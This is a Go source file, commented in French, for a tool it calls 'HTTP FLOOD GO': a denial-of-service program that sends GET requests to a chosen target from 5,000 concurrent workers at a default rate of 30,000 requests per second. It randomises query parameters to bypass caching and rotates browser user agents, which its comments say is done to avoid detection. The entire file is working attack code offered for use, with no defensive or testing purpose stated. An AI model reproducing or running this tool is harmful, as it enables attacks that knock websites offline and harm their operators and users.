package main

import (
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"os"
	"sync"
	"time"
)

func main() {
	// Paramètres en ligne de commande
	var target string
	var port int
	var duration int
	var requestsPerSecond int

	flag.StringVar(&target, "target", "example.com", "Cible à attaquer")
	flag.IntVar(&port, "port", 80, "Port de la cible")
	flag.IntVar(&duration, "duration", 60, "Durée de l'attaque en secondes")
	flag.IntVar(&requestsPerSecond, "rps", 30000, "Requêtes par seconde")
	flag.Parse()

	// Vérifier que la cible est fournie
	if target == "" {
		fmt.Println("Erreur: La cible doit être spécifiée avec -target")
		os.Exit(1)
	}

	fmt.Printf("HTTP FLOOD GO - Demarrage sur %s:%d\n", target, port)
	fmt.Printf("Duree: %d secondes\n", duration)
	fmt.Printf("Frequence: %d req/s\n", requestsPerSecond)

	// User agents pour éviter la détection
	userAgents := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:89.0) Gecko/20100101 Firefox/89.0",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/91.0.864.59",
		"Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:89.0) Gecko/20100101 Firefox/89.0",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1",
		"Mozilla/5.0 (iPad; CPU OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1",
		"Mozilla/5.0 (Android 11; Mobile; rv:89.0) Gecko/89.0 Firefox/89.0",
	}

	// Statistiques
	var requestsSent int64
	var bytesSent int64
	var errors int64
	var mu sync.Mutex

	// Créer le client HTTP optimisé pour 30K req/s
	client := &http.Client{
		Timeout: 5 * time.Second, // Augmenter le timeout pour les noms de domaine
		Transport: &http.Transport{
			MaxIdleConns:        10000,
			MaxIdleConnsPerHost: 10000,
			IdleConnTimeout:     5 * time.Second,
			DisableCompression:  true,
			DisableKeepAlives:   false,
			// Améliorer la résolution DNS
			DialContext: (&net.Dialer{
				Timeout:   10 * time.Second,
				KeepAlive: 30 * time.Second,
			}).DialContext,
		},
	}

	// Fonction worker pour envoyer des requêtes
	worker := func() {
		for {
			// Construire l'URL avec paramètres aléatoires
			url := fmt.Sprintf("http://%s:%d/?v=%d&t=%d&r=%d&x=%d&y=%d", 
				target, port, 
				rand.Int63(), 
				time.Now().Unix(), 
				rand.Int63(),
				rand.Int63(),
				rand.Int63())

			// Créer la requête
			req, err := http.NewRequest("GET", url, nil)
			if err != nil {
				mu.Lock()
				errors++
				mu.Unlock()
				continue
			}

			// Headers aléatoires
			req.Header.Set("User-Agent", userAgents[rand.Intn(len(userAgents))])
			req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
			req.Header.Set("Accept-Language", "en-US,en;q=0.5")
			req.Header.Set("Accept-Encoding", "gzip, deflate")
			req.Header.Set("Connection", "keep-alive")
			req.Header.Set("Cache-Control", "no-cache")
			req.Header.Set("Pragma", "no-cache")

			// Envoyer la requête
			resp, err := client.Do(req)
			if err != nil {
				mu.Lock()
				errors++
				mu.Unlock()
				continue
			}

			// Lire et fermer la réponse
			if resp != nil {
				io.Copy(io.Discard, resp.Body)
				resp.Body.Close()

				// Compter les bytes et requêtes
				mu.Lock()
				requestsSent++
				bytesSent += int64(len(url))
				mu.Unlock()
			}

			// Pause optimisée pour 30K req/s
			time.Sleep(50 * time.Microsecond)
		}
	}

	// Démarrer les workers
	var wg sync.WaitGroup
	startTime := time.Now()

	// Lancer 5000 workers pour 30K req/s
	for i := 0; i < 5000; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			worker()
		}()
	}

	// Afficher les statistiques
	go func() {
		ticker := time.NewTicker(1 * time.Second)
		defer ticker.Stop()

		for range ticker.C {
			elapsed := time.Since(startTime).Seconds()
			if elapsed >= float64(duration) {
				break
			}

			mu.Lock()
			rps := float64(requestsSent) / elapsed
			mbps := float64(bytesSent) / 1024 / 1024 / elapsed
			mu.Unlock()

			fmt.Printf("%d req - %.0f req/s - %.1f MB/s - Erreurs: %d\n", 
				requestsSent, rps, mbps, errors)
		}
	}()

	// Attendre la durée spécifiée
	time.Sleep(time.Duration(duration) * time.Second)

	// Statistiques finales
	elapsed := time.Since(startTime).Seconds()
	finalRPS := float64(requestsSent) / elapsed
	finalMBPS := float64(bytesSent) / 1024 / 1024 / elapsed

	fmt.Printf("\nHTTP FLOOD GO termine\n")
	fmt.Printf("Total: %d requetes\n", requestsSent)
	fmt.Printf("RPS moyen: %.0f req/s\n", finalRPS)
	fmt.Printf("Donnees: %.1f MB\n", float64(bytesSent)/1024/1024)
	fmt.Printf("Debit: %.1f MB/s\n", finalMBPS)
	fmt.Printf("Erreurs: %d\n", errors)
	fmt.Printf("Duree: %.1f secondes\n", elapsed)
}
